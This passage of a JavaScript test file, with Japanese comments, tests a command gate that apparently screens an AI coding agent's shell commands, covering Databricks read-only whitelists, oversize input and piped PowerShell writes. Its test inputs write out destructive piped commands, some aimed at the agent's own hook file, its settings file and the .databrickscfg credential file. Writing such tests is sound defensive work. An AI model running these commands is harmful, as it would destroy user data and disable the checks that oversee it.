  'jobs: list get get-permissions get-permission-levels get-run list-runs',
  'knowledge-assistants: get-permissions get-permission-levels',
  'lakeview: list get',
  'libraries: cluster-status all-cluster-statuses',
  'metastores: list get current summary',
  'model-registry: get-permissions get-permission-levels',
  'model-versions: list get',
  'notification-destinations: list',
  'online-tables: get',
  'permissions: get get-permission-levels',
  'pipelines: get get-permissions get-permission-levels get-update list-updates list-pipelines',
  'policy-families: list get',
  'provider-exchange-filters: list',
  'provider-exchanges: list get',
  'provider-files: list',
  'provider-listings: list get',
  'provider-personalization-requests: list',
  'provider-provider-analytics-dashboards: get',
  'provider-providers: list get',
  'providers: list get',
  'quality-monitors: get',
  'queries: list get',
  'queries-legacy: list get',
  'recipient-federation-policies: list',
  'recipients: list get',
  'registered-models: list get',
  'repos: list get get-permissions get-permission-levels',
  'schemas: list get',
  'secrets: list-scopes list-secrets list-acls get-acl',
  'service-principals: list get',
  'service-principals-v2: list get',
  'serving-endpoints: list get get-permissions get-permission-levels',
  'shares: list get',
  'storage-credentials: list get',
  'supervisor-agents: get-permissions get-permission-levels',
  'system-schemas: list',
  'tables: list get exists list-summaries',
  'users: list get get-permissions get-permission-levels',
  'users-v2: list get get-permissions get-permission-levels',
  'vector-search-endpoints: get-permissions get-permission-levels',
  'volumes: list read',
  'warehouses: list get get-permissions get-permission-levels get-workspace-warehouse-config',
  'workspace: list get-permissions get-permission-levels get-status',
  'workspace-bindings: get',
];
// 名前は読むだけに見えるが、中身を返すか応答の中身が help で分からないので入れない対。
const READ_DOC_EXCEPT = ['global-init-scripts get', 'connections get', 'notification-destinations get', 'provider-files get'];

test('読むだけの databricks AC-3: 読むだけの対の全部（CLI v1.6.0 に実在して分類できた 80 命令群の 182 対）に変数を付けた形は何もせず、入れない 4 対と実在しない対は ask', () => {
  // 数の固定（要件書の表・実装の一覧・この試験の写しのどれかだけを変えると落ちる）。
  const table = READ_DOC_TABLE.map(line => { const [group, verbs] = line.split(': '); return [group, verbs.split(' ')]; });
  assert.equal(table.length, 80);
  assert.equal(new Set(table.map(([group]) => group)).size, 80, '命令群の重複');
  assert.deepEqual(Object.keys(DATABRICKS_READ).sort(), table.map(([group]) => group).sort());
  for (const [group, verbs] of table) assert.deepEqual([...DATABRICKS_READ[group]], verbs, group);
  const pairs = table.flatMap(([group, verbs]) => verbs.map(verb => `${group} ${verb}`));
  assert.equal(pairs.length, 182);
  assert.equal(new Set(pairs).size, 182, '対の重複');
  // どの命令群でも見る 4 操作（list・get・get-permissions・get-permission-levels）のうち実在して分類できた対が 151、命令群を限った対が 31。
  const common = new Set(['list', 'get', 'get-permissions', 'get-permission-levels']);
  assert.equal(pairs.filter(pair => common.has(pair.split(' ')[1])).length, 151);
  for (const pair of pairs) {
    for (const [shell, text] of [['bash', `databricks ${pair} "$X" --profile DEV`], ['powershell', `databricks ${pair} $X --profile DEV`]]) {
      const result = gateOf(text, { shell, product: PRODUCT });
      assert.equal(result.action, 'none', `${label(shell, text)} → ${show(result)}`);
    }
  }
  assert.equal(READ_DOC_EXCEPT.length, 4);
  for (const pair of [...READ_DOC_EXCEPT, ...READ_ABSENT]) {
    assert.ok(!pairs.includes(pair), `${pair} が読むだけの対に入っている`);
    assertGated('bash', `databricks ${pair} "$X" --profile DEV`, { product: PRODUCT });
    assertGated('powershell', `databricks ${pair} $X --profile DEV`, { product: PRODUCT });
  }
  // 3 語以上の道・大文字・一覧に無い操作は証明しない。
  for (const text of ['databricks account groups list "$X"', 'databricks settings workspace-conf get "$X"', 'databricks Tables List "$X"', 'databricks tables delete "$X"',
    'databricks jobs list-all "$X"', 'databricks query-history list "$X"', 'databricks tokens list "$X"', 'databricks clusters events "$X"',
    'databricks jobs constructor "$X"']) assertGated('bash', text, { product: PRODUCT });
});

test('読むだけの databricks AC-5: 大きさの上限を超えた入力の判定と dangerOf の返す組は、読むだけの databricks の呼び出しでも変わらない', () => {
  // dangerOf は操作を問わず databricks の組を返す（表は変えていない）。
  for (const loose of [true, 'name']) {
    assert.ok(dangerOf('databricks tables list main "$S" --profile DEV', { loose }).groups.some(group => group.id === 'databricks'), `loose: ${loose}`);
  }
  // 上限の外（段の数）へ延ばした読むだけの呼び出しは、今までどおり対話では ask・無人では deny（証明は上限の内側だけ）。
  const long = `${'true; '.repeat(LIMITS.segments + 1)}databricks tables list main "$S" --profile DEV`;
  const talk = gateOf(long, { product: PRODUCT });
  assert.equal(talk.oversize, true, show(talk));
  assert.equal(talk.action, 'ask', show(talk));
  assert.ok(talk.groups.some(group => group.id === 'databricks'), show(talk));
  assert.equal(gateOf(long, { product: PRODUCT, unattended: true }).action, 'deny');
});

test('読むだけの databricks AC-7: 二重引用の中に変数を並べ、書けない字で終わる入力でも、証明の走査は入力の長さに比例する時間で終わる', () => {
  // 選択の重なる繰り返しの正規表現は、この形で指数的に後戻りした（$a1 を 22 個で 62 ms、1 個ごとに約 2 倍。長い名前の変数 6 個と (x) で 45 ms、1 個ごとに約 10 倍）。
  // 後戻りが戻ると判定が終わらないので、別のプロセスで時間の上限を付けて確かめる。
  const code = [
    'const { gateOf } = await import(process.argv[1]);',
    'const q = String.fromCharCode(34);',
    "const names = ['$CATALOG_NAME', '$SCHEMA_NAME', '$TABLE_PREFIX', '$ENVIRONMENT', '$REGION_NAME', '$TARGET_NAME', '$OWNER_GROUP'];",
    "const many = Array.from({ length: 20 }, (_, index) => names[index % names.length]).join(' ');",
    "const inputs = ['databricks jobs list ' + q + '$a1'.repeat(40) + '!' + q, 'databricks jobs list ' + q + '$a1'.repeat(4000) + '!' + q,",
    "  'databricks tables list main ' + q + many + ' (x)' + q, 'databricks jobs list ' + q + '${a1}'.repeat(3000) + '!' + q];",
    'const rows = [];',
    "for (const text of inputs) for (const shell of ['bash', 'powershell', 'cmd']) {",
    '  const from = performance.now();',
    '  const { action } = gateOf(text, { shell, product: { frozen: [] } });',
    '  rows.push({ shell, action, ms: performance.now() - from });',
    '}',
    'console.log(JSON.stringify(rows));',
  ].join(ch(10));
  const module = new URL('../tools/lib/command-gate.mjs', import.meta.url).href;
  const result = spawnSync(process.execPath, ['--input-type=module', '-e', code, module], { encoding: 'utf8', timeout: 30000 });
  assert.equal(result.status, 0, `判定が時間の上限（30 秒）の内に終わらなかったか、失敗した: ${result.error?.message ?? result.stderr}`);
  const rows = JSON.parse(result.stdout);
  assert.equal(rows.length, 12);
  for (const row of rows) {
    assert.ok(row.ms < 2000, `${row.shell}: ${row.ms.toFixed(0)} ms`);
    // 書けない字（!・括弧）のある引用なので、bash と PowerShell の読み方では証明せず、今までどおり ask。
    if (row.shell !== 'cmd') assert.equal(row.action, 'ask', JSON.stringify(row));
  }
});

// ---- パイプの入力を受ける書き込み（対象を読み切れない）----
// PowerShell の受け手 6 つ（Remove-Item・Move-Item・Rename-Item・Clear-Content・Set-Content・Add-Content と別名）は、引数に対象が無い時、
// パイプの値を -Path・-LiteralPath に束縛して書き込む・消す。前の段から対象を読めない形は、新しい印にし、受け手の名前を組にも数える。
test('対象を読めないパイプの入力を受ける書き込みは、対話では ask・無人では deny にし、理由に新しい印の名前と書き直しの案内を入れる', () => {
  for (const text of ['Get-Content list.txt | Remove-Item', '$x | Move-Item -Destination apps/', 'Get-ChildItem apps | ForEach-Object { $_ } | Clear-Content',
    'gci apps | Select-Object -ExpandProperty FullName | ri', 'gi apps/*.txt | Remove-Item', 'gci -Name | ri', 'Get-Content list.txt | sc -Value x',
    'Get-Content list.txt | ac -Value x', 'Get-Content list.txt | ren -NewName y', 'Get-Content list.txt | MOVE-ITEM -Destination y',
    // 今の場所の下と決まらないフォルダー（.. を含む・~・絶対パス）を -Filter・-Include で絞らずに渡す一覧は、根を知らない関門では読み切れない。
    'gci ~ | ri', 'gci .. | ri', 'gci .. -Recurse | ri', 'gci C:/temp/x -Recurse | ri', 'gci /tmp/x | Remove-Item', 'gci ../x -Force | Clear-Content', 'gci apps/../.. | del',
    // パスを出す段・一覧の段がさらに前の段からパイプの値を受ける形は、受け取ったフォルダーを読めない。
    "'tools' | gci -Filter agent-hook.mjs | ri", 'gi tools | gci -Filter agent-hook.mjs | ri', 'Resolve-Path tools | gci -Filter agent-hook.mjs | ri', "'.claude' | gci -Filter settings.json | ri", "'tools' | Get-ChildItem -Filter *.mjs | Move-Item -Destination tmp/", "'tools' | gci -Filter agent-hook.mjs | Set-Content -Value x", 'gci -Filter tools | gci -Filter agent-hook.mjs | ri', "'../tools' | gci | ri", 'gi ../tools | gci | ri', "'..' | gci | ri", "'tools/agent-hook.mjs' | Get-Item | ri", "'tools/agent-hook.mjs' | Convert-Path | ri",
    // -Filter の < > " は Win32 の照合で別の働きをするので、どれが出るかを読み切れない。
    "gci -Filter 'AGENTS<' | ri", "gci tools -Filter 'agent-hook>mjs' | ri", "gci -Filter 'tools\"' | ri"]) {
    for (const product of [null, PRODUCT]) {
      assertGated('powershell', text, { product });
      const talk = gateOf(text, { shell: 'powershell', product });
      assert.ok(talk.marks.includes(MARKS.pipe), `${text}: ${show(talk)}`);
      assert.ok(talk.groups.some(group => group.id === 'pipe-write'), `${text}: ${show(talk)}`);
      assert.match(talk.reason, /パイプの入力を受ける書き込み（対象を読み切れない）/, text);
      assert.match(talk.reason, /対象のパスを引数に書くか、`Get-Item パス \| …` の形で書き直せば自動で判定できます/, text);
    }
  }
  // シェルの分からないツール（3 つの読み方）でも、PowerShell の読み方で承認に回す。
  assert.equal(gateOfShells('Get-Content list.txt | Remove-Item').action, 'ask');
  assert.equal(gateOfShells('Get-Content list.txt | Remove-Item', { unattended: true }).action, 'deny');
});

test('前の段から対象を読めるパイプの入力・引数に対象のある受け手・範囲外の受け手・bash のパイプは、関門では何もしない', () => {
  for (const text of ['Get-ChildItem apps | Select-Object Name', 'Get-ChildItem apps -Recurse -Filter *.ts | Select-Object -First 20 FullName,Length',
    'Get-Content a.txt -Encoding utf8 | Select-Object -First 5', 'gci tmp | Remove-Item', 'gci tmp -Filter *.log | ri', 'gci -Filter *.log | ri',
    "'apps/old.txt' | Remove-Item", 'gi apps/a.txt | Move-Item -Destination apps/archive/', 'Get-Content a.txt | Set-Content b.txt',
    "'tools/agent-hook.mjs' | Set-Content apps/x.txt", "'x' | Out-File apps/out.txt", 'gci dist -Recurse | ri',
    'Get-ChildItem | Select-Object Name', 'Get-ChildItem | Where-Object Length -gt 0 | Sort-Object Name', 'Get-Content x | Select-String y',
    // 読める前の段の保護したパスは細かい判定（edit-records の productShellDenial）が deny にする。関門は印を付けない。
    'Get-Item tools/agent-hook.mjs | Remove-Item', "'.claude/settings.json' | Remove-Item",
    // 根の外・祖先の一覧でも、-Filter・-Include で絞った形は細かい判定（根の中の保護したパス・どこでも守る名前）に任せる。
    'gci C:/temp/x -Filter *.log | ri', 'gci .. -Recurse -Filter agent-hook.mjs | ri', 'gci ~ -Force -Filter .databrickscfg | ri']) {
    for (const product of [null, PRODUCT]) assertNone('powershell', text, { product });
  }
  for (const text of ['ls | grep x', 'echo a | rm']) assertNone('bash', text);
});

test('パイプの入力を受ける書き込みを 300 段並べた入力の関門の判定が 2 秒未満で返る', () => {
  for (const text of [Array.from({ length: 300 }, (_, index) => `'d${index}' | `).join('') + 'Remove-Item', Array.from({ length: 300 }, () => 'gci x | Sort-Object | ').join('') + 'Remove-Item']) {
    for (const unattended of [false, true]) {
      const started = performance.now();
      const result = gateOf(text, { shell: 'powershell', product: PRODUCT, unattended });
      const elapsed = performance.now() - started;
      assert.ok(elapsed < 2000, `${Math.round(elapsed)}ms`);
      assert.notEqual(result.action, 'none', show(result));
    }
  }
});
